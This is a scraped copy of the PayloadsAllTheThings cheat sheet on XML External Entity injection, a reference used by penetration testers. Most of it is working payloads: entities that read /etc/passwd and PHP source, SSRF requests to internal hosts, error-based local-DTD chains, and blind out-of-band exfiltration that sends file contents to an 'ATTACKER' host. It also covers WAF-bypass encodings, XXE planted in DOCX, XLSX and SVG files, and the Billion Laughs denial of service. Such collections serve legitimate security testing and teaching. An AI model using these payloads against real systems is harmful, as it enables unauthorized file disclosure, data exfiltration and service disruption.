# PayloadsAllTheThings - XML External Entity
Source: https://swisskyrepo.github.io/PayloadsAllTheThings/XXE%20Injection/
Scraped: 2026-11-29

## Tools
- staaldraad/xxeserv (xxeftp) - mini webserver with FTP for XXE payloads
- lc/230-OOB - OOB XXE server over FTP; xxe.sh generator
- enjoiz/XXEinjector - automatic OOB exploitation
- BuffaloWill/oxml_xxe - embed XXE into DOCX/XLSX/PPTX/ODT/ODG/ODP/ODS/SVG/XML/PDF/JPG/GIF
- whitel1st/docem - embed XXE/XSS in office docs
- bytehope/wwe - PoC for XXE in PHP with only LIBXML_DTDLOAD or LIBXML_DTDATTR set

## Entity types
- General entity `&name;` - usable inside XML document content. `<!ENTITY name "value">`
- Parameter entity `%name;` - usable only inside the DTD. `<!ENTITY % name "value">`
- External entity identified by SYSTEM: `<!ENTITY name SYSTEM "value">`. SYSTEM and PUBLIC nearly synonymous: `<!ENTITY xxe PUBLIC "Any TEXT" "URL">`.
Detection: `<!DOCTYPE replace [<!ENTITY example "Doe">]>` then reference `&example;` and see if it expands. Set Content-Type: application/xml.

## Retrieve files (classic)
```
<?xml version="1.0"?><!DOCTYPE root [<!ENTITY test SYSTEM 'file:///etc/passwd'>]><root>&test;</root>
```
Windows: `file:///c:/boot.ini`.

### Base64 via data: wrapper
```
<!DOCTYPE test [ <!ENTITY % init SYSTEM "data://text/plain;base64,ZmlsZTovLy9ldGMvcGFzc3dk"> %init; ]><foo/>
```

### PHP wrapper inside XXE (read PHP source, avoids parse errors on `<?php`)
```
<!DOCTYPE replace [<!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=index.php"> ]>
...<name>Jean &xxe; Dupont</name>...
```

### XInclude (when you can't modify DOCTYPE)
```
<foo xmlns:xi="http://www.w3.org/2001/XInclude">
<xi:include parse="text" href="file:///etc/passwd"/></foo>
```

## SSRF
```
<!DOCTYPE foo [ <!ELEMENT foo ANY ><!ENTITY xxe SYSTEM "http://internal.service/secret_pass.txt" >]><foo>&xxe;</foo>
```

## DoS (do NOT run on prod)
- Billion Laughs: nested entities a0..a4 each referencing 10x the prior -> exponential expansion.
- YAML anchors variant.
- Parameters Laugh (Sebastian Pipping): delayed interpretation of parameter entities, pe_1..pe_4.

## Error-based
### Local DTD confirm filename in error: `<!ENTITY % local_dtd SYSTEM "file:///abcxyz/"> %local_dtd;`
### Linux local DTDs (locate .dtd):
/usr/share/xml/fontconfig/fonts.dtd (entity `%constant` line 148), svg10.dtd, svg11.dtd, /usr/share/yelp/dtd/docbookx.dtd, scrollkeeper-omf.dtd.
Payload redefines `%constant` to inject file/eval/error chain (see fonts.dtd payload).
### Windows local DTD: C:\Windows\System32\wbem\xml\cim20.dtd - redefine `%SuperClass`. Disclose local file or HTTP response.
### Remote DTD:
Initial `<!DOCTYPE message [ <!ENTITY % ext SYSTEM "http://ATTACKER/ext.dtd"> %ext; ]><message></message>`
ext.dtd:
```
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; error SYSTEM 'file:///nonexistent/%file;'>">
%eval;
%error;
```
Alt: `<!ENTITY % eval "<!ENTITY &#x25; leak SYSTEM '%data;:///'>">` (protocol error leaks data).
`&#x25;` = URL-encoded `%` to reference an entity inside an entity definition.

## Blind OOB exfil
### Basic: load remote resource to confirm. `<!ENTITY % ext SYSTEM "http://ATTACKER/x"> %ext;` or `&test;` general entity.
### callhome (first line of /etc/passwd): `<!ENTITY % xxe SYSTEM "file:///etc/passwd"><!ENTITY callhome SYSTEM "http://ATTACKER/?%xxe;">` then `<foo>&callhome;</foo>`.
### OOB via external DTD (Yunusov 2013):
Initial `<!DOCTYPE data SYSTEM "http://ATTACKER/parameterEntity_oob.dtd"><data>&send;</data>`
DTD: `<!ENTITY % file SYSTEM "file:///sys/power/image_size"><!ENTITY % all "<!ENTITY send SYSTEM 'http://ATTACKER/?%file;'>">%all;`
### OOB + PHP filter (base64 any file including multiline): DTD uses `php://filter/convert.base64-encode/resource=/etc/passwd`.
### Apache Karaf CVE-2018-11788 (<=4.2.1/4.1.6): XXE in features file dropped to deploy folder.

## WAF bypasses
- Character encoding: parsers detect encoding via Content-Type charset, BOM, first bytes, or XML declaration. Convert payload to UTF-16BE with iconv to bypass ASCII WAFs.
- JSON endpoints: switch Content-Type json -> application/xml; convert data to XML with a single root. Error "XML document structures must start and end within the same entity" confirms XML parsing. NetSPI Content-Type Converter Burp ext.

## Exotic files
- SVG classic: `<!DOCTYPE test [ <!ENTITY xxe SYSTEM "file:///etc/hostname" >]>` then `<text>&xxe;</text>`. Also `<image xlink:href="expect://ls">`.
- SVG OOB via rasterization: external param entity to http://attacker/xxe.xml holding php filter base64 -> ftp exfil of /etc/hostname; `&exfil;` inside flowPara.
- SOAP: CDATA-wrapped DOCTYPE inside `<foo>`: `<![CDATA[<!DOCTYPE doc [<!ENTITY % dtd SYSTEM "http://10.10.10.10:22/"> %dtd;]><xxx/>]]>`.
- DOCX: inject into /_rels/.rels, [Content_Types].xml, word/document.xml, ppt/presentation.xml, xl/workbook.xml; `zip -u`. Tool oxml_xxe.
- XLSX: `7z x -oXXE xxe.xlsx`; payload in xl/workbook.xml or xl/sharedStrings.xml; rebuild with `zip -r -u` (NOT 7z - breaks magic bytes; valid shows "Microsoft Excel 2007+"). Use remote DTD + FTP to avoid rebuilding per file and to pull large/multiline files. `xxeserv -o files.log -p 2121 -w -wd public -wp 8000`.
- DTD-only control (e.g. MITM): define `%payload` = file, `%param1` builds external entity with file in URL, `%param1; %external;`.

## Notable referenced writeups (real-world)
- Detectify - read access on Google production servers via XXE (2014)
- XXE in Uber to read local files (httpsonly 2017); Blind OOB XXE at Uber 26+ domains (Raghav Bisht 2016)
- CVE-2019-8986 SOAP XXE in TIBCO JasperReports Server
- Detecting/exploiting XXE in SAML interfaces (Christian Mainka 2014); OOB XXE through SAML (Sean Melia 2017)
- Exploiting XXE in file upload (Will Vandevanter, BlackHat 2015)
- Exploiting XXE with Excel (4ARMED 2018)
- Exploiting XXE with local DTD files (Arseniy Sharoglazov/mohemiv 2018) - Cisco/Citrix payloads
- From blind XXE to root-level file read (Pieter Hiele/honoki 2018)
- Impossible XXE in PHP (Swarm/PTSecurity 2025)
